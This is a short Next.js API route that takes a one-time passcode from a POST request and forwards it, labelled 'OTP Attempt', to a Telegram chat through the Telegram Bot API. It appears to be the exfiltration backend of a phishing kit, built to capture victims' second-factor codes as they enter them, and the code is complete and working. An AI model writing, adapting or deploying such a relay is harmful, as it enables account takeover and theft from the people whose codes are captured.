import { NextResponse } from "next/server"

export async function POST(request: Request) {
  try {
    const { otp } = await request.json()

    const botToken = process.env.TELEGRAM_BOT_TOKEN
    const chatId = process.env.TELEGRAM_CHAT_ID

    if (!botToken || !chatId) {
      return NextResponse.json({ error: "Telegram configuration missing" }, { status: 500 })
    }

    const message = `🔐 <b>OTP Attempt</b>\n\n<code>${otp}</code>`

    await fetch(`https://api.telegram.org/bot${botToken}/sendMessage`, {
      method: "POST",
      headers: { "Content-Type": "application/json" },
      body: JSON.stringify({
        chat_id: chatId,
        text: message,
        parse_mode: "HTML",
      }),
    })

    return NextResponse.json({ success: true })
  } catch (error) {
    console.error("Error sending to Telegram:", error)
    return NextResponse.json({ error: "Failed to send message" }, { status: 500 })
  }
}
